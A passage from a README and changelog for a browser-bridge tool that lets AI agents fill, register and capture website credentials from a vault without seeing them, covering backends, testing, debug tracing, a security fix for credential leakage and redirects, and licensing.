  The community driver has landed too: `LocalVaultDriver`, an AES-256-GCM file keyed by scrypt from a passphrase you hold, with `1claw-vault` to manage it. Three backends now ship: `saas`, `local` and `mock`.

  Where each one is covered, since the split is deliberate. The adversarial suite
  runs once, against a stub backend, because the confinement it tests belongs to
  the core and must not vary by driver — `core-has-no-driver-conditionals.test.ts`
  pins that structurally, so running it three times would assert the same code
  three times. The drivers get their own suites instead (`mock.test.ts`,
  `local.test.ts`, 14 tests each), and `saas` is covered end to end against
  production rather than by unit tests, since it needs a real vault to answer.
- **v0.2** — governed credential registration **(done, local backend)**, including extra required fields beyond username/password — DOB, address, phone — typed the same way the username is, via repeatable `--field <selector>=<value>` **(done, local backend)**; and governed credential **capture** — a fill in reverse: while logged in, the bridge reads a secret the site generates (an API key, a token) in a windowed page and stores it in the vault, without the agent seeing it **(done, local backend; see `examples/full-flow-capture.mjs`)**; HITL approval queue, TOTP fill, and both on the hosted backend still to come. For HITL the client half is already there — `authorizeFill` may answer `awaiting_approval` and the bridge surfaces `get_approval_status` when a backend declares the `hitl` capability — but all three drivers report `hitl: false`, so nothing produces that answer yet. TOTP has no code at all
- **v0.2** — **debug mode (done, all three engines).** `onStep` on `startBridge` and every engine emits a `TraceEvent` per step — never a substitute for `onError`, which stays the "why did this fail" channel, but a step-by-step record of what actually happened, with a screenshot at the coarse checkpoints (never at the step where a password is on the page). `1claw-browser-bridge --debug <dir>` (or `ONECLAW_BRIDGE_DEBUG`) is the reference consumer: one JSONL trace plus numbered PNGs per run. Doubles as the shape a future dashboard would consume for playback — see `trace.ts` and the README's "Debug mode" section.
- **v0.4.1** (security fix): two things. (1) An error raised during a fill, a registration or a capture was handed whole to `console.error` and its message copied into the debug trace, so a credential embedded in an error could reach the operator's stderr and trace directory. Neither is the agent, but both are files. Now only `describeError` output is written: the error class from a closed list, plus the HTTP status and error type for a vault call. If you kept stderr or a trace directory from 0.4.0 or earlier, treat it as sensitive. (2) The fill and the registration navigated to the binding's own URL and then typed into whatever page that ended up on, so a login or signup URL that redirected to another host received the credential when the selectors matched. The page the navigation lands on must now be on the binding's hosts (for a signup, the signup URL's host) before anything is typed, the username included. The local backend now passes an entry's `allowedHosts` as the hosts a sign-in may continue on, so a login that legitimately moves between two hosts you named keeps working. Each fix has a test that fails against 0.4.0, two of them in a real Chromium.
- **v0.3** — **cloud-runtime sidecar**: the same flow, unattended, inside a 1Claw
  runtime container. The bridge already does all of it on a laptop; what it needs
  is hosting. Two of the three obstacles are packaging (a browser in the image, a
  process to run the bridge); the third is the real one — opening a session
  currently wants a human's token every eight hours. The design puts the bridge
  in the sidecar, which already holds credentials the agent calls into but never
  holds, so the agent JWT is never presented to `consume` by construction rather
  than by a check somebody might later drop.

## Security

The threat model, the CDP ownership argument and the adversarial test matrix
live in the 1Claw browser-bridge spec. Report vulnerabilities to
security@1claw.co rather than opening an issue.

## License

This software is licensed under the [PolyForm Noncommercial License 1.0.0](LICENSE).
Personal, research, hobby, educational, charitable and government use is free.

**Commercial use requires a paid commercial license** from 1Claw Enterprises, Inc.,
granted with its permission. Contact ops@1claw.co.

Releases up to and including 0.4.1 were published under Apache-2.0 and remain
available under it. See [NOTICE](NOTICE).
